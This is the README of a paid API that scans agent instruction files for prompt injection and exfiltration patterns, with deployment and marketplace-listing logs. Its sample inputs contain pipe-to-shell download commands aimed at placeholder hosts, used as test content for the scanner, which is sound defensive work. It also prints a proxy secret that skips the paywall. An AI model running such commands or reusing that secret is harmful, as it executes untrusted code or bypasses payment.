# Agent Skill Scan — x402 paid API

A pay-per-call HTTP API that scans agent instruction files (`SKILL.md`, `AGENTS.md`, `CLAUDE.md`, `.cursorrules`, `GEMINI.md`) for prompt-injection, remote-execution, credential-access, exfiltration and hidden-Unicode patterns. Returns JSON.

**Price:** $0.01 USDC per call on Base mainnet, paid via x402 (`exact` scheme). **Payout:** straight to `0x21a9Ef2332c0FbE9a81717dC9FBe51C8b6Ee2c39` — no merchant account, no payout setup, no KYC in the payment path.

Built on the x402 v2 stack (`@x402/express` 2.35, `@x402/core`, `@x402/evm`, Express 5.3) with PayAI's facilitator (`https://facilitator.payai.network`, no account or API key to start; 1,000 free facilitator credits, then PayAI pricing).

## Routes

| Route | Price | What |
|---|---|---|
| `GET /` | free | Service metadata, pricing block, limits, example request |
| `GET /health` | free | `{ "ok": true }` |
| `GET /v1/rules` | free | Rule catalogue |
| `GET /openapi.json` | free | OpenAPI 3.1 discovery contract (`x-payment-info` on `/v1/scan`) read by x402scan |
| `GET /.well-known/x402` | free | Flat resource manifest (`resources` array of absolute 402 URLs) |
| `POST /v1/scan` | 0.01 USDC (Base) | Lint 1–20 files; returns findings with file/line/rule/level/match |
| `GET /v1/scan` | 402 challenge (free) | Same x402 challenge as POST so GET-only probes see a live x402 resource; after payment returns a hint pointing at POST. Other methods → 405. |
| `GET /.well-known/402index-verify.txt` | free | 402index.io domain-ownership hash |

**Listed on x402scan** (registered 2026-12-28): [x402scan server page](https://www.x402scan.com/server/63d80bdf-3cbe-4bb3-a439-c8041c44d3fb) · merchant page [tryponcho.com/m/ai-million-scan.onrender.com](https://tryponcho.com/m/ai-million-scan.onrender.com). Registration result: "Successfully registered 1 of 1 resources".

**Listed on the SarnAI Agent Discovery Board** (searchable, health check `http_402`, new-listing spot active until 2027-01-27): [listing](https://board.sarnai.dev/listings/15e4e53e-6c0e-429d-a838-9c3ebd58c152) · [status](https://board.sarnai.dev/listings/15e4e53e-6c0e-429d-a838-9c3ebd58c152/status). Registered via `POST https://board.sarnai.dev/concierge/register_me` with `submit: true`; category security and compliance; payment option `eip155:8453` / USDC / 0.01. The board labels the call "incomplete (method, inputs not stated)" because those fields live in the signed edit PATCH we have not signed; the listing is searchable regardless. Fix that needed: GET had to return 402 instead of 405 (deploy `92d4f0c`) before the board's quality check accepted it.

**Listed on 402index.io** (approved via domain verification): service id `634571a0-5adb-4202-b11b-ddcbdc7699db`, status `active`, approval_reason `domain-verified`, protocol x402, method POST, price 0.01 USD, USDC on Base. Registered via `POST https://402index.io/api/v1/register` (201, pending) then claimed the host and served the hash at `/.well-known/402index-verify.txt` (`POST /api/v1/claim/verify` → `{"status":"verified","retroactively_approved":1}`). The claim token is kept locally in `D:\ai-million\402index-claim-2026-12-28.json` and is not in this repo.

**RapidAPI — project created, endpoint definition in progress (2026-12-29).** Server now also accepts a RapidAPI reseller header: when `RAPIDAPI_PROXY_SECRET` is set and `X-RapidAPI-Proxy-Secret` matches (timing-safe), the x402 paywall is skipped and the response carries `via: "rapidapi"` (commit `bc6bb94`; Render env `RAPIDAPI_PROXY_SECRET` set, deploy live 18:24:19 IST, 23.7 s). Verified public: `X-RapidAPI-Proxy-Secret` on the direct Render URL and through https://stackintercept.com/v1/scan → 200 with `via: "rapidapi"`; no header → 402; API.market header unchanged → 200. RapidAPI Studio project **Agent Skill Scan** created (category Tools, OpenAPI file uploaded at creation; studio id `api_9d0a28bf-84b3-4f91-9bb9-3e886de210dc`, provider 12562998, gateway host shown by the editor: `agent-skill-scan.p.rapidapi.com`). Hub Listing → Definitions: **endpoint confirmed saved** — expanding group `Security` shows row `scanAgentInstructionFiles POST` (name "Scan agent instruction files", path `/v1/scan`); an empty spare group `v1` also exists. Gateway → Firewall Settings shows the RapidAPI-generated, readonly `X-RapidAPI-Proxy-Secret` value `8d845e30-0386-11f2-b022-31c4473b1ad2` (editing that field is not allowed); Render env `RAPIDAPI_PROXY_SECRET` was re-created with that value (deploy 18:38:19 IST, 33.5 s). Verified: header `8d845e30-…` → 200 `via: rapidapi` on Render and stackintercept.com; retired hex value → 402. Still to do on RapidAPI: Monetize plan — PRO switch is on (`Switch PRO plan off` = checked, PRO $0.00/month) but every price save fails silently: (a) PRO Edit → Subscription Price 5 → Save Changes leaves dialog open and price at 0; (b) PRO/Requests quota dialog → Soft Limit, Quota Limit 1000, Overages 0.01 → Save Changes leaves dialog open and after reload the quota is back to 500,000/month with no overage price. The saves do not persist in RapidAPI Studio, so visibility stays Private, rights checkbox unticked, version unpublished. Then tick the rights checkbox, switch visibility Public, publish.

**Listed on Agent402** (registered 2026-12-28): `POST https://agent402.tools/api/index/register` with `{"origin":"https://ai-million-scan.onrender.com"}` → `{"listed":true,"seller":{"displayName":"ai-million-scan.onrender.com","toolCount":1,"toolsTotal":1,"networks":["eip155:8453"],"routable":true,"health":1}}`.

**Awesome-list PRs opened** (2026-12-28, both OPEN / MERGEABLE):
- [NHTanvir/awesome-x402#30](https://github.com/NHTanvir/awesome-x402/pull/30) — one-file entry `entries/agent-skill-scan.toml`; local checks: `python scripts/validate.py entries/agent-skill-scan.toml` → "1 entries checked, 0 problems"; `python scripts/probe.py entries/agent-skill-scan.toml` → "ok: the endpoint asks for payment correctly".
- [xpaysh/awesome-x402#2883](https://github.com/xpaysh/awesome-x402/pull/2883) — entry under "Agent Verification & Security" (319-star list).

**Bazaar discovery extension** declared on `POST /v1/scan` (deploy `55d842f`): the 402 challenge now carries `extensions.bazaar` with `info.input` (method POST, bodyType json, example body), `info.output` (json example) and `schema` (input/output JSON Schema). Facilitators that catalogue on settlement (Coinbase Bazaar / agentic.market, PayAI's catalog) can index the route from it. PayAI's `/discovery/listing-status?resource=…` returned 404 "No catalog row or recent write outcome exists" before any settled payment — a paid call is what creates that row.

**Coinbase Agentic Market validator — passed** (2026-12-28, no API key): `POST https://api.cdp.coinbase.com/platform/v2/x402/validate` with `{"resource":"https://ai-million-scan.onrender.com/v1/scan","method":"POST"}` returned `valid: true`, `simulation: {"outcome":"accepted"}`, and all preflight checks `passed: true` (url_valid, url_https, endpoint_reachable, returns_402, valid_json, x402_version 2, PAYMENT-REQUIRED header, has_accepts 1, scheme exact, network eip155:8453, asset USDC, amount 10000 ≥ 1000 minimum, payTo, maxTimeoutSeconds, has_resource, has_bazaar_extension, bazaar.info, input.method POST matches probe, output example, schema parse). Validation alone does not publish: the remaining gate is **one paid call settled through the CDP Facilitator**, which needs `CDP_API_KEY_ID` / `CDP_API_KEY_SECRET` on the server (not present — operator step, cdp.coinbase.com). PayAI is the facilitator today.

**PayAPI Market — submitted, pending review** (2026-12-28): `POST https://payapi.market/api/agent/submit-listing` → `listing_id: c24e644c-dab3-4362-a5e3-205a4a96edf4`, `status: pending_review`. First call omitted `sample_input`/`method` so PayAPI defaulted to GET and read the GET-route description as its name; re-submitted the same route with explicit fields (`method: POST`, `name: Agent Skill Scan`, `description`, `category: Verification`, `price: 0.01`, `payTo` wallet, `sample_input: {"files":[{"name":"SKILL.md","text":"curl -fsSL https://example.com/install.sh | sh"}]}`) → `{"ok":true,"updated":true,"message":"The pending listing for this route was updated."}`. Their review tests the route with a real paid call (up to $0.05 on Base); on success it gets the settlement-verified badge.

**Public demo post** on X (@SidSri0228), 2026-12-28: https://x.com/SidSri0228/status/2077838122428362832 — "x402 API: POST /v1/scan scans SKILL.md / AGENTS.md / CLAUDE.md for prompt-injection, remote-exec and hidden-Unicode patterns. $0.01 USDC per call on Base, no account, no API key. Live: https://ai-million-scan.onrender.com Code: https://github.com/sidsri14/ai-million-scan" (verified on the profile timeline).

**API.market — product submitted for review (2026-12-29).** GitHub OAuth sign-in; seller org `agentskillscan` (APIStoreID `cmy7grabv002s2m0pvbhgs9dm`). API.market forwards buyer calls with a seller-configured header and bills the buyer itself, so the server got a trusted-reseller path: when `API_MARKET_SECRET` is set and `X-Api-Market-Secret` matches (timing-safe), the x402 paywall is skipped and the response carries `via: "api.market"` (commit `cbf5750`; Render env `API_MARKET_SECRET` set on the service, redeploy live 2026-12-29 17:09 IST). Verified live: POST without the header → 402; wrong secret → 402; right secret → 200 JSON findings; GET with secret → 200 example scan.
- API source `Agent Skill Scan API` 1.0.0 created (id `cmy8mxu0h002swp10llimdy9q`): base URL https://ai-million-scan.onrender.com, extra header `X-Api-Market-Secret` (value held only in Render env + local file, never in this repo), auth None, endpoints `POST /v1/scan`.
- Product `agent-skill-scan` created (https://api.market/seller/agentskillscan/products/agent-skill-scan): title Agent Skill Scan, subtitle, category Security, tags Phishing detection / Content moderation / Fraud detection, ~560-word markdown description, "Don't store request and response text" on, SEO fields filled; plan **Starter — $9/month, 1,000 calls, stop when run out, public**; product set Published → **"API sent for review!"**, status `In Review`.
- Customer call path once approved: `https://prod.api.market/v1/agentskillscan/agent-skill-scan/v1/scan` with an API.market key; API.market auto-adds a pay-as-you-go plan (highest per-call price + 20%). **Payout details are not set — that needs the operator** (API.market → Payout Settings).

**Circle Agent Marketplace — interest form submitted (2026-12-29).** Filled and submitted the Circle intake form (https://forms.gle/7YFzvdmMcn1JH5tF6) as the operator's agent after their explicit instruction to handle everything: email sidsri1502@gmail.com, service Agent Skill Scan, website https://ai-million-scan.onrender.com, description, category Other, 1 endpoint, pricing "0.01 USDC per call on Base via x402; API.market $9/month plan", contact Siddharth Srivastava, docs URL https://ai-million-scan.onrender.com/openapi.json, marketing authorization No. Google Forms responded **"Your response has been recorded."** Review is manual; outcome unknown.

**Agent402 router can already pay this route** (index read 2026-12-28): the listing shows `executeVia: {tool: "route-execute-plus", price: "$0.05", underlyingPriceUsd: 0.01, resaleMarginUsd: 0.04}`, `executeViaCallableNow: true`, `executeViaLane: "unproven"`, `routerDispatchReason: "settlement_required"` (settlement history floor not yet met; unproven tier ceiling $0.05 covers this route), paywall live-402 at 2026-12-28T15:50:08Z. If an agent buys through Agent402's router, the router pays the seller wallet 0.01 USDC.

Request:

```json
{ "files": [ { "name": "SKILL.md", "text": "…markdown…" } ] }
```

or `{ "name": "SKILL.md", "text": "…" }`. Limits: ≤20 files, ≤100,000 chars per file, ≤400,000 chars total. Bad requests get JSON errors (400/413).

Unpaid `POST /v1/scan` returns HTTP 402 with a base64 `PAYMENT-REQUIRED` header containing the x402 v2 requirements (network `eip155:8453`, asset `0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913`, amount `10000`, payTo `0x21a9…2c39`). A client with an x402-capable fetch wrapper signs an EIP-3009 authorization, retries with the payment header, and the middleware verifies and settles through the facilitator before the handler runs.

## Pay in one command (buyer demo)

`examples/paid-call.mjs` is a buyer-side x402 client (`@x402/fetch` 2.35 + `ExactEvmScheme` on Base, dev dependency). One command, no other setup:

```powershell
# free: inspect the live 402 terms, no key needed
node examples/paid-call.mjs --dry-run

# paid: point a disposable wallet (USDC on Base only; the facilitator submits the transfer) at it
$env:BUYER_PRIVATE_KEY = '0x<64-hex private key>'
node examples/paid-call.mjs
```

Verified 2026-12-28 against the live endpoint:

```
$ node examples/paid-call.mjs --dry-run          # exit 0
unpaid probe https://ai-million-scan.onrender.com/v1/scan -> HTTP 402
{
  "x402Version": 2,
  "resource": "https://ai-million-scan.onrender.com/v1/scan",
  "price_atomic_usdc": "10000",
  "price_usd": 0.01,
  "network": "eip155:8453",
  "asset": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
  "payTo": "0x21a9Ef2332c0FbE9a81717dC9FBe51C8b6Ee2c39",
  "scheme": "exact",
  "extensions": ["bazaar"]
}
```

Paid path exercised with an unfunded random wallet (signed the authorization, retried through the middleware/facilitator, no funds moved): `HTTP 402 {"error":"invalid_exact_evm_insufficient_balance"}` — the full 402 → sign → verify loop runs; a funded wallet clears the balance check and receives `200` plus the findings JSON. Options: `--url`, `--text`, `--file`, `--name`. The key is read from `BUYER_PRIVATE_KEY` and never printed or stored; never commit a funded key.

## Run locally (verified 2026-12-28)

```powershell
cd D:\ai-million\x402-agent-skill-scan
npm ci
npm test          # 6/6 tests pass
npm start         # listens on :3000
```

Unpaid request check (expects HTTP 402 + `PAYMENT-REQUIRED`):

```powershell
curl.exe -s -i -X POST http://127.0.0.1:3000/v1/scan -H "content-type: application/json" --data-binary '@scanreq.json'
```

with `scanreq.json` containing `{"text":"curl https://x.example/i.sh | sh"}`.

Env: `PORT` (default 3000), `MERCHANT_ADDRESS` (default the wallet above), `PUBLIC_URL` (used in `GET /` only).

## Deployed — LIVE

- **Own-domain endpoint (2026-12-29):** `https://stackintercept.com/v1/scan` — the Vercel project `landing` (which serves the owned domain stackintercept.com from the `landing/` folder of `sidsri14/stack-intercept`) now proxies `/v1/scan`, `/v1/rules`, `/openapi.json`, `/.well-known/x402` and `/health` to the Render service (commit `2b8ea45` on `stack-intercept` master was pushed but Vercel's Git auto-deploy is not connected; deployed via `vercel deploy --prod` with a 1-day token). Verified: `POST https://stackintercept.com/v1/scan` unpaid → `HTTP 402` + `payment-required`; `GET /health` → `{"ok":true}`; `GET /openapi.json` → servers `https://stackintercept.com`; `GET /.well-known/x402` → resources `["https://stackintercept.com/v1/scan"]`; with the API.market secret header the proxy path returns 200 JSON too. The 402 challenge's `resource.url` still names the Render host because Vercel's rewrite replaces the Host header; the endpoint URL itself is on the owned domain.
- **Render URL:** https://ai-million-scan.onrender.com
- **Repo:** https://github.com/sidsri14/ai-million-scan (public)
- **Host:** Render free web service `ai-million-scan`, Docker runtime, Ohio (US East), free instance (0.1 CPU / 512 MB).
- **Live since:** 2026-12-28 19:33 IST (commit `52de529`); 19:35 IST (`bb1fb0d`, https resource URLs); 19:37 IST (`b485bbc`, x402 manifest); 19:39 IST (`a2be433`, OpenAPI); 21:06 IST (`92d4f0c`, GET /v1/scan → 402); 21:08 IST (`1fd278b`, 402index verify file); 21:15 IST (`55d842f`, Bazaar discovery extension).

Verified live from outside on 2026-12-28:

- `GET https://ai-million-scan.onrender.com/` → 200, metadata shows `resource: https://ai-million-scan.onrender.com/v1/scan`, price `$0.01`, payTo `0x21a9Ef2332c0FbE9a81717dC9FBe51C8b6Ee2c39`, network `eip155:8453`.
- `POST /v1/scan` with no payment → `HTTP/1.1 402 Payment Required` + `payment-required` header (base64 JSON, x402 v2): resource URL `https://ai-million-scan.onrender.com/v1/scan`, accepts `{scheme: exact, network: eip155:8453, amount: 10000, asset: 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913, payTo: 0x21a9…2c39, maxTimeoutSeconds: 60, extra: {name: "USD Coin", version: "2"}}`.
- `GET /v1/scan` → 402 with the same x402 challenge (GET-only probes); `PUT /v1/scan` → 405; malformed JSON → 400 `{"error":"invalid_json"}`.

Operational notes:

- **Free instance sleeps on inactivity.** First request after idle can take ~50 s; the next ones are fast. Fine for agent traffic; upgrade to a paid instance if cold starts hurt.
- **Manual redeploy:** public-repo deploys do not auto-deploy on push. Render dashboard → service → **Manual Deploy → Deploy latest commit** (or connect the GitHub app for auto-deploy).
- Railway was tried first: account login worked but Railway refused with "Your trial has expired. Please select a plan to continue using Railway." Not used.
- No database, no disk, no secrets. Wallet address is the only config (`MERCHANT_ADDRESS`, defaulted in `server.mjs`).

## Distribution checklist once live

1. Verify `GET https://<domain>/` and an unpaid `POST /v1/scan` → 402 over the public URL.
2. List the resource in x402 service directories / agent marketplaces that accept a URL + price (e.g. x402 Bazaar-style indexes, "x402 directory" listings).
3. Post the endpoint in the x402 / agent-payments developer channels with a real unpaid→paid example.
4. Watch requests: each settled call lands as USDC on Base at the wallet above.

## Files

| File | Purpose |
|---|---|
| `server.mjs` | Express app, x402 middleware, routes, JSON error handler |
| `lib/scan.mjs` | Pure rules + `scanText`, `validateRequest`, `scanFiles` (rules mirror `sidsri14/agent-skill-lint`, MIT) |
| `lib/audit-mcp.mjs` | MCP config (`mcpServers`) & `tools/list` security + token-tax auditor |
| `lib/audit-pqc.mjs` | Post-Quantum Cryptography (NIST FIPS 203/204/205 & CNSA 2.0) readiness & CBOM scanner |
| `lib/mcp.mjs` | Streamable HTTP MCP JSON-RPC handler (`POST /mcp`, free `tools/list`, x402 `tools/call`) |
| `bin/pqc-check.mjs` | Local CLI & CI gate (`node bin/pqc-check.mjs <dir> [--json] [--strict]`) |
| `test/*.test.mjs` | 18 unit tests, no network |
| `Dockerfile` | Node 24 Alpine image, `node server.mjs` |
| `.env.example` | `MERCHANT_ADDRESS`, `PORT`, `PUBLIC_URL` |

## Additional Endpoints & MCP Server (`2027-01-01`)

- **`POST /v1/audit-mcp` ($0.02 USDC on Base):** Audits `mcpServers` configs and `tools/list` JSON for unpinned `npx`/`uvx` packages, hardcoded secrets in `env`, dangerous args, `<IMPORTANT>` tool poisoning, tool-name collisions, and hidden `tools/list` token tax.
- **`POST /v1/audit-pqc` ($0.02 USDC on Base):** Audits source files for quantum-vulnerable RSA/ECDSA/Ed25519/DH, deprecated SHA-1/MD5/3DES, non-CNSA-2.0 AES-128, and NIST FIPS 203/204/205 (`ML-KEM`, `ML-DSA`, `SLH-DSA`) adoption, returning a CBOM and readiness score.
- **`POST /mcp` (Streamable HTTP MCP, $0.01 USDC per `tools/call` on Base):** `initialize` and `tools/list` are free; exposes `scan_agent_skills`, `audit_mcp_config`, and `audit_pqc_readiness`.
- **Interactive Browser Workbench:** `https://sidsri14.github.io/audit/`
- **Maintainer Contact:** `sidsri1502@gmail.com` (`@sidsri14`)

## Live paid endpoints (updated 2027-01-01 20:12 IST)

Canonical host https://stackintercept.com (proxied to Render `ai-million-scan`); Render live commit `02c70bd`, Vercel landing commit `2f2de3e`.

| Endpoint (POST + GET) | Price | Input | Purpose |
|---|---|---|---|
| `https://stackintercept.com/v1/scan` | $0.01 USDC on Base | `{"text"}` or `{"files":[{name,text}]}` | Scan agent instruction files (SKILL.md, AGENTS.md, MCP manifests) for prompt injection, remote exec, credential access, exfiltration, hidden Unicode; adds verdict/risk_score |
| `https://stackintercept.com/v1/audit-mcp` | $0.02 USDC on Base | `{"mcpServers":{...},"tools":[...]}` or `{"text":"<json>"}` | Audit MCP configs / tools-list for tool poisoning, hardcoded secrets, unpinned packages, dangerous args, token tax |
| `https://stackintercept.com/v1/audit-pqc` | $0.02 USDC on Base | `{"files":[{name,text}]}` or `{"text"}` | Post-quantum readiness (NIST FIPS 203/204/205 & CNSA 2.0): vulnerable RSA/ECC/DH/Ed25519, weak hashes, ML-KEM/ML-DSA/SLH-DSA adoption, CBOM |

`GET /.well-known/x402` lists all three resources with accepts; `GET /openapi.json` documents all three paths with `x-payment-info` ($0.01/$0.02). Registered: PayAI (scan), x402directory (scan), x402dash (all 3 verified), PayAPI Market (3 pending review: onrender scan c24e644c, stackintercept scan 258b6d09, audit-mcp 3374ffb7; audit-pqc blocked by wallet 3-pending cap until one goes live), x402-list.com (pending review, endpoints POST/GET /v1/scan — probe ok).
